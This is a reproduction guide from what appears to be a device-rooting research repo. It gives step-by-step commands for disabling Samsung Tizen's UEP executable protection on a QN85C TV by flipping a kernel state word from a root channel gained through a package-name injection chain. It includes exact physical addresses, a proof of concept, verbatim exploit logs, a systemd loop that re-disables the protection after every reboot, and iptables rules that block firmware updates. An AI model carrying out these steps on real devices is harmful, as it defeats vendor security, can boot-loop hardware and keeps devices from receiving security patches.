# Reproduction

Tested here: Samsung QN85C (Tizen 7.0, T-PTMC, kernel 5.4.77 armv7l),
2026-12-05. The state-word address is per firmware image — other models need
their own derivation first ([STATE-WORD.md](STATE-WORD.md)). Device addresses
are placeholders: `<TV_IP>` for the TV, `<HOST_IP>` for the host serving the
payload.

Source documents for the device facts: `fdet-module-disassembly.md` §5 and
`uep-disable-report.md` — local companion analyses under
samsung-tv-root-elevation, not part of this repo.

## Prerequisites

1. Developer mode ON on the TV, with the host IP added to the dev-mode
   allow-list (the host IP gate). sdb must be reachable on port 26101.
2. A PIN-gated root exec channel: the Tizen Tap Service, or any equivalent
   channel that runs commands as uid 0. The PIN is entered on the TV; do not
   store it in scripts, notes, or this repo.
3. Upstream tooling for the foothold and root
   ([github.com/chris-ritsen/samsung-tv-root](https://github.com/chris-ritsen/samsung-tv-root)):
   the SVE-2025-50109 package-name injection, then the archive-root route to
   an authenticated uid-0 agent.
4. The flip payload, either:
   - the upstream FdetProbe payload (the QN90B payload pattern), or
   - this repo's compact PoC: build `poc/` (`UepFlip.cs`); its runtimeconfig
     targets Microsoft.NETCore.App 3.1.3 to match the QN85C's signed
     `/usr/bin/dotnet` (Core 3.1).

## 1. Stage the assembly

A managed assembly is data: it is placed on the TV and handed to the signed
`/usr/bin/dotnet`. Serve it over LAN HTTP from the host and fetch it onto the
TV's `/tmp`:

```sh
# host
dotnet build -c Release            # for poc/ (UepFlip)
python3 -m http.server 8000 --directory <output-dir>

# TV, via the root channel
curl -o /tmp/UepFlip.dll http://<HOST_IP>:8000/UepFlip.dll
```

All commands below run on the TV through the root channel, under the signed
runtime: `/usr/bin/dotnet`.

## 2. Read the neighborhood (read-only)

```sh
/usr/bin/dotnet /tmp/FdetProbe.dll read-words 0x20973700 24
# or, with this repo's PoC:
/usr/bin/dotnet /tmp/UepFlip.dll read 20973700 24
/usr/bin/dotnet /tmp/UepFlip.dll anchors 20973710
```

Anchor checklist — before any write, all seven words of the neighborhood at
`0x20973710` (word indices 4–10 of the read above) must match:

| word index | physical address | expected (armed) |
| --- | --- | --- |
| 4 | `0x20973710` | `c0826364` |
| 5 | `0x20973714` | `c0826280` |
| 6 | `0x20973718` | `c0862a4c` |
| 7 | `0x2097371C` | `00000001` — the state word, armed |
| 8 | `0x20973720` | `00000000` |
| 9 | `0x20973724` | `000004e2` |
| 10 | `0x20973728` | `0000000a` |

If any anchor mismatches, stop: this image's word is elsewhere. Re-derive per
[STATE-WORD.md](STATE-WORD.md) before writing anything.

## 3. Flip

Compare-before-write: the new value is written only if the word currently
equals the expected value; a mismatch aborts without writing.

```sh
/usr/bin/dotnet /tmp/FdetProbe.dll write-words-if <state-word-phys> 0 0x1 0x0
# QN85C:
/usr/bin/dotnet /tmp/FdetProbe.dll write-words-if 0x2097371C 0 0x1 0x0
# or, with this repo's PoC:
/usr/bin/dotnet /tmp/UepFlip.dll flip 2097371C 0x1 0x0
```

Arguments: physical address, word index within the mapping (`0`), expected
current value, replacement value. `WRI_RC=0` on success.

## 4. Verify

1. **Read-back.** Re-read the neighborhood in a fresh process: the state word
   must read `00000000`, and every other anchor must be intact.
2. **Exec-wall test.** Copy a binary to `/tmp` and execute it. Pre-flip this
   was EPERM at uid 0 from four separate paths; post-flip it must succeed:

   ```sh
   cp /bin/bash /tmp/tsh5 && chmod 755 /tmp/tsh5 && /tmp/tsh5 -c "echo UEP_WALL_LIFTED"; echo EXEC_RC=$?
   ```

3. **Service health.** The status endpoint must report
   `"diagnosis":"Everything looks healthy."` with root still connected.

## 5. Restore (re-arm)

```sh
/usr/bin/dotnet /tmp/FdetProbe.dll write-words-if <state-word-phys> 0 0x0 0x1
# QN85C:
/usr/bin/dotnet /tmp/FdetProbe.dll write-words-if 0x2097371C 0 0x0 0x1
```

Same compare-before-write guard, in reverse: `1` is written only if the word
currently reads `0`. This returns the TV to Samsung's intended armed state
without a reboot.

## 6. Reboot behavior

Two facts, neither alone:

- The *word* is volatile: the kernel re-arms it to `1` at every boot, and the
  root processes die with the reboot. Without a re-arm mechanism the flip is
  a one-shot per boot.
- On this device the *disable* is persistent: a boot-time re-arm loop
  re-applies `1 -> 0` within one loop interval after every boot. Verified
  across a real soft reboot (2026-12-05/06): the kernel re-arms the word at
  boot, the loop's first flip logs `state 1->0 ok`, later iterations log
  `state=0 already-disabled` (idempotent), and the post-reboot exec test
  printed `WALL_LIFTED_POST_REBOOT RC=0`.

## 7. Optional: install the re-arm loop

To make the flip survive reboots, install the per-boot loop. On the tested
device this ships inside the sideloaded TAP service ("Tizen Tap Service",
wgt id `GJBBYNLkgP`, build `0.2.2+4d2f945.20261206T0240`). The mechanism,
also usable as a manual install:

- Root re-acquisition: the archive-root injection chain arms uid 0
  automatically right after cold boot (the service's
  `service/src/root/developer.ts`).
- On every successful arm, `service/src/root/uepflip.ts` writes
  `/opt/etc/tap/uep-flip.sh` and the unit
  `/run/systemd/system/tv-uep-flip.service` (`Restart=always`, 300 s loop),
  then starts it. The unit runs
  `/usr/bin/dotnet /opt/etc/tap/FdetProbe.dll uep-flip`.
- `/opt/etc` is the only reboot-surviving writable area on this firmware
  (persistent vdfs); `/run` is tmpfs, so the unit is recreated on every arm
  by design.
- The probe payload trio (`FdetProbe.dll` + `.deps.json` +
  `.runtimeconfig.json`) ships inside the service package (`service/fdet/`);
  an ensure hook diff-copies it to `/opt/etc/tap`, so a service self-update
  refreshes the payload and a reboot never loses any of it.
- `uep-flip` mode is fail-safe: it first self-anchors on the SFD neighborhood
  (page `0x20973000`, offsets `0x710`/`0x714`/`0x718`/`0x728` vs
  `0xC0826364`/`0xC0826280`/`0xC0862A4C`/`0xA`) and exits `3` on mismatch —
  firmware moved the word: log and leave alone; then checks idempotently
  (exit `0`, "already-disabled", when the word is `0`); then performs the
  compare-before-write `1 -> 0` (exit `4` on any unexpected value). The 300 s
  loop is a backstop for a killed or partial unit; the arm hook also fires an
  immediate ensure.

Reboot-verified log excerpt (`/opt/var/tv-uep-flip.log`):

```text
[12-05 21:46:30] flip exit 0
flip page=0x20973000 state=0 already-disabled
[12-05 21:51:46] uep-flip started (pid 6222)
flip page=0x20973000 state 1->0 ok
[12-05 21:51:48] flip exit 0
```

Note: while the loop is active it re-flips any armed word within one loop
interval, so keeping a restore (section 5) requires stopping the loop as well.

### OTA behavior (honest boundary)

- A full firmware OTA re-arms the word to `1` at the next boot (kernel
  re-init). The loop re-disables it seconds after the arm, so the exposure
  window is boot-to-arm, not permanent.
- An OTA that also resets dev-mode/host IP, or replaces the TAP service,
  needs the bootstrap re-run (`npm run full-bootstrap`) — the only known
  route to full reassertion of control.
- Update-side countermeasures on the tested device (same rewrite-per-arm
  pattern): `tv-ota-block.service` (`/opt/etc/tap/ota-block.sh`) applies
  iptables at start and re-asserts every 60 s (`iptables -C` idempotent) —
  DROP udp/tcp :53 outside the LAN subnet, DROP :853, DROP tcp/udp :443 to
  `8.8.8.8`/`8.8.4.4`/`1.1.1.1`/`1.0.0.1`/`9.9.9.9` (kills an observed
  8.8.8.8:53 DNS bypass). The Buxton auto-update toggle is daemon-cached, so
  flip it via the TV UI only. Per-host Pi-hole regexes for
  samsungotn/samsungcloudcdn are the user-side durable layer.

## Safety notes

- Both directions are compare-before-write, so a wrong expected value aborts
  without writing.
- Writing the wrong word can boot-loop; the upstream record includes a Q90T
  that boot-looped on a verifier-entry patch. Anchor-check before every write,
  and never write anything but `0` or `1` into the state word (`8` is the
  verifier's return code, never a word value — see
  [STATE-WORD.md](STATE-WORD.md)).
- The staged kernel-patch alternative (force the verifier to return 8) cannot
  boot on the live TV with software alone: Samsung's verified boot signs every
  boot component. The RAM flip is the demonstrated route.

## Evidence from the tested run

QN85C, `<TV_IP>`, 2026-12-05. Verbatim from the tested run (full file:
`evidence/live-read-2026-12-05.txt`):

```text
$ /usr/bin/dotnet /tmp/FdetProbe.dll write-words-if 0x2097371C 0 0x1 0x0
words_before word=0 00000001 00000000 000004e2 0000000a 00000000 00000000 00000000 00000000
words_before word=8 00000180 c0973740 c0973740 c02a8640 00000122 00000000 000057f2 c0046114
words_before word=16 3b200000 e4ac8d80 00000004 0000ea60 00000001 00000181 c0973774 c0973774
words_after word=0 00000000 00000000 000004e2 0000000a 00000000 00000000 00000000 00000000
words_after word=8 00000180 c0973740 c0973740 c02a8640 00000122 00000000 000057f2 c0046114
words_after word=16 3b200000 e4ac8d80 00000004 0000ea60 00000001 00000181 c0973774 c0973774
WRI_RC=0

$ /usr/bin/dotnet /tmp/FdetProbe.dll read-words 0x20973700 24
read_words physical=0x20973700 page=0x20973000 offset=0x700 words=24
words word=0 00000000 00000000 00000000 00000000 c0826364 c0826280 c0862a4c 00000000
words word=8 00000000 000004e2 0000000a 00000000 00000000 00000000 00000000 00000180
words word=16 c0973740 c0973740 c02a8640 00000122 00000000 000057f2 c0046114 3b200000

$ cp /bin/bash /tmp/tsh5 && chmod 755 /tmp/tsh5 && /tmp/tsh5 -c "echo UEP_WALL_LIFTED"; echo EXEC_RC=$?
UEP_WALL_LIFTED
EXEC_RC=0

{"ok":true,"ts":"2026-12-06T02:20:27.338Z","diagnosis":"Everything looks healthy.",
 "developer":{"mode":true,"source":"root-read"},
 "sdbd":{"process":true,"port":"open","handshake":"ok","lastArmError":null},
 "root":{"listening":true,"connected":true,"root":true,"identity":{"uid":0}},
 "services":{"homebrew":"up"},"memory":{"pressure":"low"},"oom":{"kills":[],"source":"root-dmesg"}}
```

Reading the block: `words_before word=0` starts at the state word — first
value `00000001` (armed) becomes `00000000` in `words_after word=0`, and the
read-back confirms `0` at `0x2097371C` (word index 7 of the fresh read) with
all anchors intact. The exec-wall test prints `UEP_WALL_LIFTED` with
`EXEC_RC=0`, and the health endpoint reports "Everything looks healthy."
Kernel log stayed silent on both sides: dmesg carries no uep/sfd/smack denial
pre-flip and no "UEP has been disabled" post-flip, because that log fires only
on the module's own disable path, which a direct FDET write bypasses.